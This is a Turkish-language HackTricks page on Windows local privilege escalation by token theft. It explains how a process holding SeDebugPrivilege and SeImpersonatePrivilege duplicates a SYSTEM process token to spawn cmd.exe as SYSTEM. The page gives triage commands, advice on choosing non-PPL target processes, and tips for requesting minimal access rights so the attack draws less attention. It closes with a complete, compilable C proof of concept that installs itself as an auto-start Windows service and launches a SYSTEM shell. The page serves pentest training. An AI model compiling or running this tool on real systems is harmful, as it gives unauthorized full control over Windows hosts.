# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - Belirteç Kopyalama

{{#include ../../banners/hacktricks-training.md}}

Bu sayfa, zaten **`SeDebugPrivilege`** ve **`SeImpersonatePrivilege`** ayrıcalıklarına sahip **Yüksek Bütünlük** düzeyindeki bir bağlamın uygun bir **SYSTEM** sürecini açtığı **manuel belirteç hırsızlığı** varyantını ele alır, **belirteçini çoğaltır** ve **bu belirteçle yeni bir süreç başlatır** .

Ayrıcalıklı bir yönetici sürecinden hızlıca `SYSTEM` kabuğu açmanız yeterliyse, şuna da göz atın:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Süreç tanıtıcısı üzerinden erişim yolunuz **yoksa** ancak **`SeImpersonatePrivilege`** ayrıcalığınız varsa, **adlandırılmış kanal / Potato** yöntemi genellikle daha kolaydır:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Hızlı ön değerlendirme

Belirteç kopyalama yöntemini denemeden önce, geçerli sürecin zaten işe yarar bir bağlamda çalıştığını doğrulayın:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** , DACL'leri normalde erişiminizi engellese bile birçok **korumasız** SYSTEM sürecini açmanızı sağlar.
- Sonrasında **`SeImpersonatePrivilege`** ayrıcalığı, **`CreateProcessWithTokenW`** işlevini kullanmayı pratik hale getirir.
- Belirteç kopyalama yöntemi size yalnızca zayıf veya filtrelenmiş bir SYSTEM belirteci veriyorsa, **başka bir SYSTEM sürecinden** belirteç çalmanız yeterlidir.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Hedef süreci dikkatle seçin

Teknik genellikle **`lsass.exe`** üzerinden gösterilir, ancak modern Windows'ta bu çoğu zaman **yanlış hedeftir**:

- **LSA Koruması / RunAsPPL** etkinse, **`lsass.exe`** korumalıdır ve `SeDebugPrivilege` ayrıcalığına sahip normal bir yönetici işlemi bile onu açamaz.<sup>[[2]](#references)</sup>
- **PPL olmayan SYSTEM süreçlerini** tercih edin; örneğin **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** veya erken başlatılan bir **`svchost.exe`** örneği.
- **Korumalı süreçler** ile **`System`** veya **`csrss.exe`** gibi bazı özel süreçler, bu teknik için kullanıcı modunda gerçekçi hedefler değildir.
- Çoğaltmadan önce hedef belirtecin gerçekten istediğiniz ayrıcalıklara sahip olup olmadığını doğrulamak için yükseltilmiş olarak çalışan **Process Hacker / Process Explorer** kullanın.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>Uygulamada önem taşıyan API ayrıntıları

Birçok herkese açık PoC, **`PROCESS_ALL_ACCESS`** ve **`TOKEN_ALL_ACCESS`** ister; ancak bu, gerekenden daha fazla dikkat çeker. Uygulamada:

- Hedef süreci yalnızca ihtiyaç duyduğunuz haklarla açın (genellikle **`PROCESS_QUERY_INFORMATION`** veya **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Belirteci, süreç oluşturmak için gereken haklarla açın: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Bir **`DuplicateTokenEx(..., TokenPrimary, ...)`** çağrısıyla **birincil belirteç** oluşturun; yalnızca kimliğe bürünme belirteci yeni bir süreç oluşturmak için yeterli değildir.
- **`CreateProcessWithTokenW`** çağrısı **`1314`** hatasıyla başarısız olursa, **`CreateProcessAsUserW`** kullanın.
- Bir **hizmetten / Oturum 0'dan** başlatıyorsanız, **`CreateProcessWithTokenW`** işlevinin alt süreci **çağıranın oturumunda** tuttuğunu unutmayın. Görünür bir masaüstü kabuğuna ihtiyacınız varsa **`CreateProcessAsUserW`** kullanın ve belirteci istediğiniz oturuma taşıyın.<sup>[[1]](#references)</sup>

Modern, asgari bir akış şöyle görünür:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>Tam hizmet PoC'si

Aşağıdaki kod, **`SeDebugPrivilege` ve `SeImpersonatePrivilege` ayrıcalıklarından yararlanarak** **SYSTEM olarak çalışan** ve **belirteğin tüm ayrıcalıklarına** sahip bir işlemin belirtecini kopyalar. Bu durumda, temel işlevin çalıştığını doğrulamak için kod derlenip **Windows hizmeti ikilisi** olarak kullanılabilir.<sup>[[3]](#references)</sup>

**Yükseltmenin gerçekleştiği kodun** ana bölümü **`Exploit`** işlevinin içindedir. Bu işlevde, **`lsass.exe`** dosyasının arandığını, belirtecinin **kopyalandığını** ve son olarak bu belirteğin, kopyalanan belirteğin tüm ayrıcalıklarına sahip yeni bir **`cmd.exe`** başlatmak için kullanıldığını görebilirsiniz.

Modern sistemlerde genellikle **`lsass.exe`** yerine, örneğin **PPL olmayan başka bir SYSTEM işlemi** kullanmak isteyebilirsiniz; **`winlogon.exe`**, **`wininit.exe`** veya **`services.exe`**.

Belirteğin tümüne veya çoğu ayrıcalığına sahip SYSTEM olarak çalışan diğer işlemler şunlardır: **`services.exe`**, **`svchost.exe`** (ilk çalışanlardan bazıları), **`wininit.exe`**, **`csrss.exe`**... Genellikle **korunan bir işlemden belirteç kopyalayamayacağınızı** unutmayın.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [CreateProcessWithTokenW işlevi (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Ek LSA korumasını yapılandırma (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Programımı hizmet olarak çalıştırma (cboard.cprogramming.com) – PoC'de kullanılan Windows hizmeti iskeleti](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
